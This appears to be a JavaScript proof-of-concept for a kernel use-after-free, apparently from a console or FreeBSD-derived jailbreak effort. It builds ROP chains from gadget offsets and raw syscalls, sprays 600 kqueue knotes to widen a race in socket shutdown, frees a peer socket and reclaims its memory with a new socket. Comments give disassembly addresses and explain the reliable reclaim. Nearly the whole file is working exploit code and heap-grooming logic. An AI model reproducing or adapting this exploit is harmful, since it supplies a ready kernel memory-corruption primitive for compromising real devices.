// probe123 — deterministic peer UAF, no timer guessing.
//
// The shutdown path 0x80b2d870(S) -> 0x80b2d7c0 does, in this order:
//   0x80b2d7c7  or byte [S+0x118], 0x20      ; so_rcv.sb_state |= SBS_CANTRCVMORE
//   0x80b2d7d1  rbx = [S+0x448]              ; CAPTURE the netcontrol peer T
//   0x80b2d7d8  test word [S+0x178], 0x1bc
//   0x80b2d7f0  call 0x80b2d650(S, S+0x88)   ; WALK S's so_rcv knlist
//   0x80b2d813  test byte [S+0x10], 1        ; SS_NOFDREF
//   0x80b2d82a  lock(rbx+0xf0)
//   0x80b2d82f  word [rbx+0x76] = 0xa5       ; USE the captured peer
//
// 0x80b2d650 walks S's knlist (SLIST head first; the newest knote is inserted
// at the head).  filt_soread now returns 1 for every knote because the walk is
// only reached after SBS_CANTRCVMORE was set.  We put a WAKER knote last, so
// it is the first one processed: it wakes the closer thread during the walk.
//
// The closer thread is already blocked in kevent(Kw).  It wakes with the peer
// already captured, closes T (freeing it in its own syscall/CPU), allocates a
// fresh socket R (same UMA zone, same CPU, LIFO -> reuses T's chunk), sleeps
// until the walk has finished, then reads R's SO_ERROR.  The shutdown then
// writes 0xa5 into the reclaimed R and locks R's valid sb_mtx.  Clean oracle.
//
// The filler knotes after the waker are the window: 600 * ~80-160 ns.  The waker
// is the SLIST head only if it is attached after all fillers, which the main
// chain guarantees (fillers run in a helper thread, main sleeps, then attaches
// the waker).
//
// WARNING: panic/hang only if the closer is too slow to reclaim before the
// shutdown's use; the 600-knote walk should dwarf the ~25 us wake+close+socket.
const P123_FILL = 600;
const P123_CLOCK_MONOTONIC = 4;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const SOCKPAIR = b + 0x1cb00;
  const KQUEUE = b + 0x1d2d0;
  const KEVENT = b + 0x1b4b0;
  const THR = b + 0x1d470;
  const THR_EXIT = b + 0x1b6d0;
  const MOV_EDI = native_context.module + 0x25b5a51;
  const STORE_EDI = b + 0x2bc07;
  const WRAP = t.syscall_wrapper;

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const mb = (n) => malloc(n); // big chain buffers: fully overwritten by emit
  const emit = (H, words) => {
    for (let i = 0; i < words.length; i++) write64(H + i * 8, words[i]);
  };
  const mkThread = (st, size) => {
    const tls = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const p = m(0x68);
    write64(p, t.pop_rax);
    write64(p + 0x10, st);
    write64(p + 0x18, size);
    write64(p + 0x20, tls);
    write64(p + 0x30, ct);
    write64(p + 0x38, pt);
    return p;
  };
  const ts = (ms) => {
    const p = m(16);
    write64(p, 0);
    write64(p + 8, ms * 1000000);
    return p;
  };

  const svS = m(16);          // svS[0] = S (owner, hammered), svS[1] = S_peer
  const svT = m(16);          // svT[0] = T (peer, freed),     svT[1] = T_peer
  const linkbuf = m(16);      // {fd0=T, fd1=S, delay=-1}
  write32(linkbuf + 8, 0xffffffff);
  const ch = m(0x20);         // struct kevent change
  write16(ch + 8, -1);        // EVFILT_READ
  write16(ch + 10, 1);        // EV_ADD
  const scratch = m(8);       // filler-thread kqueue fd scratch
  const kqW = m(8);           // waker kqueue (created before the fillers)
  const tSlot = m(8);
  const rSlot = m(8);
  const evbuf = m(0x40);
  const val = m(4);
  const len = m(4);
  write32(len, 4);
  const kret = m(8);
  const cret = m(8);
  const sret = m(8);
  const lret = m(8);
  const tBefore = m(16);
  const tAfter = m(16);
  const tWake = m(16);
  const tsBlock = ts(30);
  const ts3 = ts(3);
  const ts5 = ts(5);
  const ts20 = ts(20);
  const ts50 = ts(50);
  const rl = m(16);
  write64(rl, 4096);
  write64(rl + 8, 4096);

  // ---------- helper thread: attach P123_FILL EVFILT_READ knotes to S ----------
  // The libkernel stubs are `mov rax,N; mov r10,rcx; syscall; ret`; on success
  // only rax/rcx/r11 are clobbered, so rsi=ch, rdx=1, r8=0, r9=0 survive across
  // both kqueue() and kevent().  Only rcx (4th arg) must be refreshed per call.
  // 10 words/knote = 80 B keeps 600 knotes inside the 64 KiB stage arena.
  const st0 = mb(0x1000 + P123_FILL * 10 * 8 + 0x100);
  const H0 = st0 + 0x1000;
  const w0 = [];
  // ch.ident = S fd (once)
  w0.push(t.pop_rdi, svS, MOV_EDI, t.pop_rsi, ch, STORE_EDI);
  // kevent(kq, ch, 1, NULL, 0, NULL) constant arguments (once)
  w0.push(t.pop_rsi, ch, t.pop_rdx, 1, t.pop_r8, 0, t.pop_r9, 0);
  for (let i = 0; i < P123_FILL; i++) {
    w0.push(
      KQUEUE,
      t.pop_rdi, scratch, t.store_rax,          // kq = kqueue()
      t.pop_rdi, scratch, MOV_EDI,              // rdi = kq fd
      t.pop_rcx, 0,                             // eventlist = NULL
      KEVENT,                                   // kevent(kq, ch, 1, 0,0,0)
    );
  }
  w0.push(t.pop_rdi, 0, THR_EXIT);
  emit(H0, w0);

  // ---------- closer thread: block, then free T + reclaim + read SO_ERROR ----------
  const stC = mb(0x2000);
  const HC = stC + 0x1000;
  const wC = [];
  // kevent(kq, NULL, 0, evbuf, 1, 30ms)  -- blocks until the waker knote fires
  wC.push(
    t.pop_rax, 363,
    t.pop_rdi, kqW, MOV_EDI,
    t.pop_rsi, 0,
    t.pop_rdx, 0,
    t.pop_rcx, evbuf,
    t.pop_r8, 1,
    t.pop_r9, tsBlock,
    WRAP,
    t.pop_rdi, kret, t.store_rax,
  );
  // clock_gettime(MONOTONIC, tWake)
  wC.push(
    t.pop_rax, 232,
    t.pop_rdi, P123_CLOCK_MONOTONIC,
    t.pop_rsi, tWake,
    t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
    WRAP,
  );
  // close(T)
  wC.push(
    t.pop_rax, 6,
    t.pop_rdi, tSlot, MOV_EDI,
    t.pop_rsi, 0, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
    WRAP,
    t.pop_rdi, cret, t.store_rax,
  );
  // R = socket(AF_UNIX=1, SOCK_STREAM=1, 0) -- reclaims T's UMA chunk
  wC.push(
    t.pop_rax, 97,
    t.pop_rdi, 1, t.pop_rsi, 1, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
    WRAP,
    t.pop_rdi, rSlot, t.store_rax,
  );
  // let the shutdown walk reach its peer write
  wC.push(
    t.pop_rax, 240,
    t.pop_rdi, ts5,
    t.pop_rsi, 0, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
    WRAP,
  );
  // getsockopt(R, SOL_SOCKET, SO_ERROR, &val, &len)
  wC.push(
    t.pop_rax, 118,
    t.pop_rdi, rSlot, MOV_EDI,
    t.pop_rsi, 0xffff,
    t.pop_rdx, 0x1007,
    t.pop_rcx, val,
    t.pop_r8, len,
    t.pop_r9, 0,
    WRAP,
  );
  wC.push(t.pop_rdi, 0, THR_EXIT);
  emit(HC, wC);

  // ---------- main chain ----------
  const calls = [];

  // best-effort raise of RLIMIT_NOFILE (syscall 195), so 800 kqueues fit
  calls.push({
    raw: [t.pop_rax, 195, t.pop_rdi, 8, t.pop_rsi, rl, t.pop_rdx, 0,
      t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP],
    tag: 'rlimit',
  });

  calls.push({ address: SOCKPAIR, args: [1, 1, 0, svS], tag: 'spS' });
  calls.push({ address: SOCKPAIR, args: [1, 1, 0, svT], tag: 'spT' });

  calls.push({ raw: [t.pop_rdi, svT, MOV_EDI, t.pop_rsi, tSlot, STORE_EDI], tag: 'tsave' });

  // linkbuf = {fd0=T (peer), fd1=S (owner), -1}
  calls.push({ raw: [t.pop_rdi, svT, MOV_EDI, t.pop_rsi, linkbuf, STORE_EDI], tag: 'lbT' });
  calls.push({ raw: [t.pop_rdi, svS, MOV_EDI, t.pop_rsi, linkbuf + 4, STORE_EDI], tag: 'lbS' });
  calls.push({
    raw: [t.pop_rax, 99, t.pop_rdi, -1, t.pop_rsi, 0x20000024, t.pop_rdx, linkbuf,
      t.pop_rcx, 12, t.pop_r8, 0, t.pop_r9, 0, WRAP,
      t.pop_rdi, lret, t.store_rax],
    tag: 'link24',
  });

  // reserve the waker kqueue before the fillers (so an fd-limit hit in the
  // filler thread cannot starve the waker)
  calls.push({ raw: [KQUEUE, t.pop_rdi, kqW, t.store_rax], tag: 'kqw' });

  // fillers first
  calls.push({ address: THR, args: [mkThread(st0, 0x1000), 0x68], tag: 'thr_fill' });
  calls.push({ rax: 240, address: WRAP, args: [ts20, 0, 0, 0, 0, 0], tag: 'settle_fill' });

  // waker knote LAST -> SLIST head of S's so_rcv knlist
  calls.push({ raw: [t.pop_rdi, svS, MOV_EDI, t.pop_rsi, ch, STORE_EDI], tag: 'wid' });
  calls.push({
    raw: [t.pop_rdi, kqW, MOV_EDI, t.pop_rsi, ch,
      t.pop_rdx, 1, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, KEVENT],
    tag: 'wake_add',
  });

  // closer blocks on the waker
  calls.push({ address: THR, args: [mkThread(stC, 0x1000), 0x68], tag: 'thr_close' });
  calls.push({ rax: 240, address: WRAP, args: [ts3, 0, 0, 0, 0, 0], tag: 'settle_close' });

  calls.push({ rax: 232, address: WRAP, args: [4, tBefore, 0, 0, 0, 0], tag: 'tbefore' });
  calls.push({
    raw: [t.pop_rax, 134, t.pop_rdi, svS, MOV_EDI, t.pop_rsi, 2,
      t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP,
      t.pop_rdi, sret, t.store_rax],
    tag: 'shutdown',
  });
  calls.push({ rax: 232, address: WRAP, args: [4, tAfter, 0, 0, 0, 0], tag: 'tafter' });

  calls.push({ rax: 240, address: WRAP, args: [ts50, 0, 0, 0, 0, 0], tag: 'tail' });
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [
    { tag: 'val', addr: val, length: 4 },
    { tag: 'kret', addr: kret, length: 8 },
    { tag: 'cret', addr: cret, length: 8 },
    { tag: 'lret', addr: lret, length: 8 },
    { tag: 'sret', addr: sret, length: 8 },
    { tag: 'before', addr: tBefore, length: 16 },
    { tag: 'after', addr: tAfter, length: 16 },
    { tag: 'wake', addr: tWake, length: 16 },
    { tag: 'svS', addr: svS, length: 8 },
    { tag: 'svT', addr: svT, length: 8 },
  ];
  return calls;
}
